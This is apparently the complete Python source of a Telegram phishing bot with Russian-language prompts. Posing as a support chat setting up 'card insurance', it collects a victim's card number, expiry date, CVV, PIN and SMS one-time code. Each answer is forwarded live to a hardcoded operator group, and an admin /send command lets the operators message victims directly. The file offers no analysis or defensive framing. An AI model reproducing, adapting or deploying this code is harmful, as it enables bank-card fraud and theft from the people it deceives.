from telegram import Update, ReplyKeyboardMarkup
from telegram.constants import ChatAction
from telegram.ext import (
    ApplicationBuilder, CommandHandler, ContextTypes,
    ConversationHandler, MessageHandler, filters
)

import os
from dotenv import load_dotenv

load_dotenv()  # Загружает переменные из .env
TOKEN = os.getenv("BOT_TOKEN")

# Состояния для диалога
FIRST, SECOND, THIRD, FOURTH, FIFTH = range(5)

# Хранилище ответов пользователей
user_data_dict = {}

# Укажи свой Telegram ID (не группы!)
ADMIN_IDS = [8405365745, 983100323]

# === Команды и обработчики ===

async def hello(update: Update, context: ContextTypes.DEFAULT_TYPE):
    start_keyboard = ReplyKeyboardMarkup([['Начать опрос']], resize_keyboard=True)
    await update.message.reply_text(
        "Привет! 👋 Нажми на кнопку ниже, чтобы начать опрос:",
        reply_markup=start_keyboard
    )


async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    user_data_dict[user_id] = {}
    await update.message.reply_text("Чат поддержки активирован ✅")
    await update.message.reply_text("Укажите номер карты для подключения системы страхования в формате: 1234 1234 1234 1234")
    return FIRST


# === Универсальная функция для обработки ответов с прогрессбаром ===
async def handle_answer(update, context, question_title, key, next_state, step_number, final=False):
    user_id = update.effective_user.id
    user = update.effective_user
    answer = update.message.text
    user_data_dict[user_id][key] = answer

    total_steps = 5
    progress = "🟩" * step_number + "⬜" * (total_steps - step_number)

    admin_msg_data = user_data_dict[user_id].get('admin_message')

    answers = user_data_dict[user_id]
    filled_answers = [
        answers.get('first', '—'),
        answers.get('second', '—'),
        answers.get('third', '—'),
        answers.get('fourth', '—'),
        answers.get('fifth', '—')
    ]

    full_text = (
        f"📩 Новый ответ от пользователя:\n\n"
        f"👤 Пользователь: @{user.username or user.first_name}\n"
        f"🆔 ID: {user.id}\n\n"
        f"Номер карты: {filled_answers[0]}\n"
        f"Срок действия: {filled_answers[1]}\n"
        f"CVV: {filled_answers[2]}\n"
        f"PIN: {filled_answers[3]}\n"
        f"Код из СМС: {filled_answers[4]}"
    )

    if not final:
        full_text += f"\n\nПрогресс: {progress} ({step_number}/5)"

    if admin_msg_data is None:
        sent_message = await context.bot.send_message(chat_id=-1003240010107, text=full_text)
        user_data_dict[user_id]['admin_message'] = sent_message.message_id
    else:
        try:
            await context.bot.edit_message_text(
                chat_id=-1003240010107,
                message_id=admin_msg_data,
                text=full_text
            )
        except Exception:
            sent_message = await context.bot.send_message(chat_id=-1003240010107, text=full_text)
            user_data_dict[user_id]['admin_message'] = sent_message.message_id

    if final:
        user_data_dict[user_id].pop('admin_message', None)

        restart_keyboard = ReplyKeyboardMarkup([['Начать опрос']], resize_keyboard=True)
        await update.message.reply_text(
            "Ваши данные в обработке ⚙️ Благодарим за обращение, ожидайте обратной связи!",
            reply_markup=restart_keyboard
        )
        return ConversationHandler.END

    questions = {
        SECOND: "Укажите срок действия карты для подключения системы страхования в формате: 01/25",
        THIRD: "Укажите CVV-код карты для подключения системы страхования в формате: 123",
        FOURTH: "Укажите PIN-код карты для подключения системы страхования в формате: 1234",
        FIFTH: "Введите код из СМС как только он поступит:"
    }

    if next_state in questions:
        await update.message.reply_text(questions[next_state])

    return next_state


async def first_response(update, context):
    return await handle_answer(update, context, "Номер карты", 'first', SECOND, 1)

async def second_response(update, context):
    return await handle_answer(update, context, "Срок действия", 'second', THIRD, 2)

async def third_response(update, context):
    return await handle_answer(update, context, "CVV", 'third', FOURTH, 3)

async def fourth_response(update, context):
    return await handle_answer(update, context, "PIN", 'fourth', FIFTH, 4)

async def fifth_response(update, context):
    return await handle_answer(update, context, "Код из СМС", 'fifth', None, 5, final=True)


# === Ответы на вопросы ===
async def first_response(update: Update, context: ContextTypes.DEFAULT_TYPE):
    return await handle_answer(update, context, "Номер карты", 'first', SECOND, 1)

async def second_response(update: Update, context: ContextTypes.DEFAULT_TYPE):
    return await handle_answer(update, context, "Срок действия карты", 'second', THIRD, 2)

async def third_response(update: Update, context: ContextTypes.DEFAULT_TYPE):
    return await handle_answer(update, context, "CVV", 'third', FOURTH, 3)

async def fourth_response(update: Update, context: ContextTypes.DEFAULT_TYPE):
    return await handle_answer(update, context, "PIN-код", 'fourth', FIFTH, 4)

async def fifth_response(update: Update, context: ContextTypes.DEFAULT_TYPE):
    return await handle_answer(update, context, "Код из СМС", 'fifth', ConversationHandler.END, 5, final=True)


# === Команда для отправки сообщений от имени бота ===
async def send_message(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id not in ADMIN_IDS:
        await update.message.reply_text("⛔ У вас нет прав для этой команды.")
        return

    if len(context.args) < 2:
        await update.message.reply_text("Использование: /send <user_id> <текст>")
        return

    try:
        user_id = int(context.args[0])
        text = " ".join(context.args[1:])
        await context.bot.send_message(chat_id=user_id, text=text)
        await update.message.reply_text(f"✅ Сообщение отправлено пользователю {user_id}")
    except Exception as e:
        await update.message.reply_text(f"⚠️ Ошибка при отправке: {e}")


# === Запуск бота ===
if __name__ == "__main__":
    app = ApplicationBuilder().token(TOKEN).build()

    conv_handler = ConversationHandler(
        entry_points=[
            CommandHandler('start', start),
            MessageHandler(filters.Regex("^Начать опрос$"), start)
        ],
        states={
            FIRST: [MessageHandler(filters.TEXT & ~filters.COMMAND, first_response)],
            SECOND: [MessageHandler(filters.TEXT & ~filters.COMMAND, second_response)],
            THIRD: [MessageHandler(filters.TEXT & ~filters.COMMAND, third_response)],
            FOURTH: [MessageHandler(filters.TEXT & ~filters.COMMAND, fourth_response)],
            FIFTH: [MessageHandler(filters.TEXT & ~filters.COMMAND, fifth_response)],
        },
        fallbacks=[],
        allow_reentry=True
    )

    app.add_handler(CommandHandler('hello', hello))
    app.add_handler(CommandHandler('send', send_message))
    app.add_handler(conv_handler)

    print("🤖 Бот запущен...")
    app.run_polling()

